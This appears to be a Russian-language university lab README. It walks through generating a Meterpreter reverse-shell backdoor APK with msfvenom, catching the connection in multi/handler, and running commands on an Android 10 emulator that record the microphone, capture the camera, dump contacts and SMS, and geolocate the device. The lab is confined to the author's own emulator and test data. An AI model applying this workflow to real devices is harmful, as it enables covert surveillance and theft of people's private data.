# Лабораторная работа № 3. Взлом Android с использованием msfvenom (Metasploit Framework)

В этой работе показано, как с помощью `msfvenom` из состава Metasploit Framework сгенерировать Android-приложение с полезной нагрузкой `android/meterpreter/reverse_tcp`, принять обратное подключение в `multi/handler` и выполнить команды Android Meterpreter на подконтрольном эмуляторе.

Стенд рассчитан на macOS с Apple Silicon. **Атакующая сторона** (Kali Linux, msfvenom, msfconsole) запускается в Docker на базе `kalilinux/kali-rolling` с пакетом `metasploit-framework`. **Жертва** — эмулятор Android 10 (API 29, arm64) с образом Google APIs: его нельзя полноценно запустить внутри Docker Desktop на macOS, поэтому он работает на хосте через Android Emulator и подключается к контейнеру через проброшенный порт `4444`.

[Задание](Lab__3_Android.docx) · [Отчёт Word](Отчет%20по%20лабораторной%20работе%20№%203.docx) · [Отчёт PDF](Отчет%20по%20лабораторной%20работе%20№%203.pdf) · [Снимки экрана](screenshots/)

- **Посмотреть результат** — откройте отчёт Word или PDF: в разделах 2–5 по шагам показаны сборка образа, подготовка эмулятора, генерация и разбор APK, установка, получение сессии Meterpreter и выполнение команд `record_mic`, `webcam_snap`, `webcam_stream`, `dump_contacts`, `dump_sms`, `geolocate`. Тексты Dockerfile и скриптов приведены в приложении А.
- **Повторить стенд** — нужны Docker Desktop, Android SDK (эмулятор, `adb`, образ `system-images;android-29;google_apis;arm64-v8a`) и JDK/build-tools для сборки вспомогательного приложения `NetLoc` (готовый APK уже лежит в `host/netloc/netloc.apk`). Команды выполняются из папки этой лабораторной работы (`Лабораторные/3`).

> Все действия выполняются только с собственным эмулятором и тестовыми данными. APK с Meterpreter является учебным бэкдором; не устанавливайте его на чужие устройства и не используйте без разрешения.

## Что находится в проекте

| Файл | Назначение |
| --- | --- |
| `Dockerfile` | Образ Kali Linux с `metasploit-framework` (msfvenom, msfconsole), `aapt`, `apksigner`, `zipalign`, `unzip`, `file`, `tmux` |
| `scripts/generate-apk.sh` | Генерирует `/lab/out/andro.apk` командой `msfvenom -p android/meterpreter/reverse_tcp LHOST=... LPORT=...` |
| `scripts/inspect-apk.sh` | Показывает тип, SHA-256, состав APK, манифест, разрешения и результат проверки подписи |
| `scripts/handler.rc` | Ресурсный файл msfconsole: `use multi/handler`, payload, порт, `exploit -j` |
| `scripts/session.rc` | Вспомогательный пример команд `sessions -l` и `sessions -i 1` |
| `host/prepare-emulator.sh` | Подготавливает тестовые данные в эмуляторе через `adb`: контакт, SMS, координаты |
| `host/netloc/` | Исходники и APK вспомогательного приложения `NetLoc`: задаёт mock-координаты для `NETWORK_PROVIDER`, чтобы `geolocate` работал на эмуляторе |
| `screenshots/` | Снимки терминала и кадр камеры, использованные в отчёте |
| `out/` | Результаты запуска: `andro.apk`, записи, дампы, снимки (не входит в образ) |

## Быстрый запуск

### 1. Собрать образ атакующего

```sh
docker build --progress=plain -t lab3-msfvenom .
```

Образ занимает около 4,06 ГБ: основной объём — `metasploit-framework`, Ruby и JRE. Полноценная виртуальная машина с Kali Linux не требуется.

### 2. Запустить эмулятор Android 10

Создайте AVD на образе `system-images;android-29;google_apis;arm64-v8a` (например, через Android Studio Device Manager) и запустите его без окна:

```sh
~/Library/Android/sdk/emulator/emulator -avd Lab3_API_29 \
  -no-window -no-audio -no-boot-anim -gpu swiftshader_indirect \
  -no-snapshot -wipe-data -memory 2048 -cores 4 -dns-server 8.8.8.8,1.1.1.1
```

Проверьте, что устройство видно:

```sh
adb devices -l
```

Подготовьте тестовые данные (контакт, SMS, GPS-координаты) и вспомогательный `NetLoc` для `geolocate`:

```sh
bash host/prepare-emulator.sh
```

### 3. Сгенерировать APK

```sh
docker run --rm -v "$PWD/out:/lab/out" lab3-msfvenom \
  /lab/scripts/generate-apk.sh 10.0.2.2 4444 /lab/out/andro.apk
```

`10.0.2.2` — специальный адрес эмулятора, указывающий на loopback хоста. На реальном телефоне в локальной сети вместо него указывается IP компьютера с Kali, например `192.168.1.117`, как в методичке. Эквивалентная команда из методички:

```sh
msfvenom -p android/meterpreter/reverse_tcp LHOST=10.0.2.2 LPORT=4444 R > andro.apk
```

Проверить APK:

```sh
docker run --rm -v "$PWD/out:/lab/out" lab3-msfvenom \
  /lab/scripts/inspect-apk.sh /lab/out/andro.apk
```

### 4. Запустить обработчик

Запустите контейнер с пробросом порта `4444` и интерактивным msfconsole:

```sh
docker run -d --name lab3-attacker -p 4444:4444 -v "$PWD/out:/lab/out" lab3-msfvenom sleep infinity
docker exec -it lab3-attacker msfconsole -q
```

Внутри msfconsole выполните команды из методички (для нашего стенда `LHOST` обработчика — `0.0.0.0`, чтобы принять подключение с проброшенного порта):

```
use multi/handler
set PAYLOAD android/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT 4444
exploit
```

### 5. Установить APK и открыть приложение на эмуляторе

Во втором терминале:

```sh
adb install out/andro.apk
adb shell monkey -p com.metasploit.stage -c android.intent.category.LAUNCHER 1
```

При первом запуске Android 10 покажет окно совместимости и проверки разрешений для старого `targetSdkVersion=17`: нажмите **Continue** (в безоконном эмуляторе это можно сделать командой `adb shell input tap 969 2133`) и запустите приложение ещё раз:

```sh
adb shell monkey -p com.metasploit.stage -c android.intent.category.LAUNCHER 1
adb shell ps -A | grep metasploit
```

После подключения в msfconsole появится строка `Meterpreter session 1 opened`. Если консоль сразу перешла в `meterpreter >`, можно выполнить `background`, затем `sessions -l` и `sessions -i 1` — как в методичке.

### 6. Команды в сессии Meterpreter

```
sysinfo
getuid
help
record_mic -d 5 -f /lab/out/record_mic.wav -p false
webcam_list
webcam_snap -p /lab/out/webcam_snap.jpg -q 75 -v false
webcam_stream -i 1 -d 3 -q 50 -v false -s /lab/out/stream.jpeg -t /lab/out/stream.html
lcd /lab/out
dump_contacts
dump_sms
geolocate
```

Файлы сохраняются в `out/` на хосте: `record_mic.wav`, `webcam_snap.jpg`, `stream.jpeg`, `contacts_dump_*.txt`, `sms_dump_*.txt`.

## Результаты, зафиксированные в отчёте

- `andro.apk`: 11 759 байт, SHA-256 `8de5e73090a9850e800e10a96855dfcf3b74f3855cab3c58393264f6fbbd8433`; пакет `com.metasploit.stage`, 22 разрешения, `minSdk=10`, `targetSdk=17`.
- Сессия: Meterpreter `dalvik/android`, Android 10, архитектура `aarch64`, пользователь `u0_a145`, PID 4677.
- `record_mic`: WAV, 16 бит, моно, 8000 Гц, 40 000 байт (≈2,5 с).
- `webcam_snap`: JPEG 640×480, 42 КБ; `webcam_stream`: HTML-плеер `stream.html` и кадр `stream.jpeg` 640×480.
- `dump_contacts`: 1 контакт (Иван Иванов, +79990000001).
- `dump_sms`: 1 входящее SMS от +79990001122.
- `geolocate`: широта 47.2225, долгота 39.7188 (тестовые координаты Ростова-на-Дону).

## Ограничения и замечания

- `android/meterpreter/reverse_tcp` — staged-полезная нагрузка: APK содержит небольшой stager, а полный Meterpreter загружается по сети с обработчика.
- `apksigner verify` выдаёт `DOES NOT VERIFY` для APK msfvenom, поскольку v1-подпись использует SHA-256/RSA при заявленном `minSdk=10..17`; на Android 10 установка при этом проходит успешно. Если бы установка завершалась ошибкой `PARSE ERROR`, APK нужно переподписать (например, `apksigner` или `signapk`, как указано в методичке).
- В Android 11+ фоновый сервис не имеет доступа к камере без разрешения `SYSTEM_CAMERA`, поэтому для `webcam_*` в стенде выбран Android 10 (API 29).
- `android_geolocate` в Metasploit читает последнее известное местоположение именно `NETWORK_PROVIDER`, а команда эмулятора `adb emu geo fix` заполняет только `gps`. Для демонстрации `geolocate` вспомогательное приложение `NetLoc` задаёт mock-координаты сетевого провайдера; на реальном телефоне это не требуется.
- Стенд предназначен только для учебного эмулятора и собственных тестовых данных.
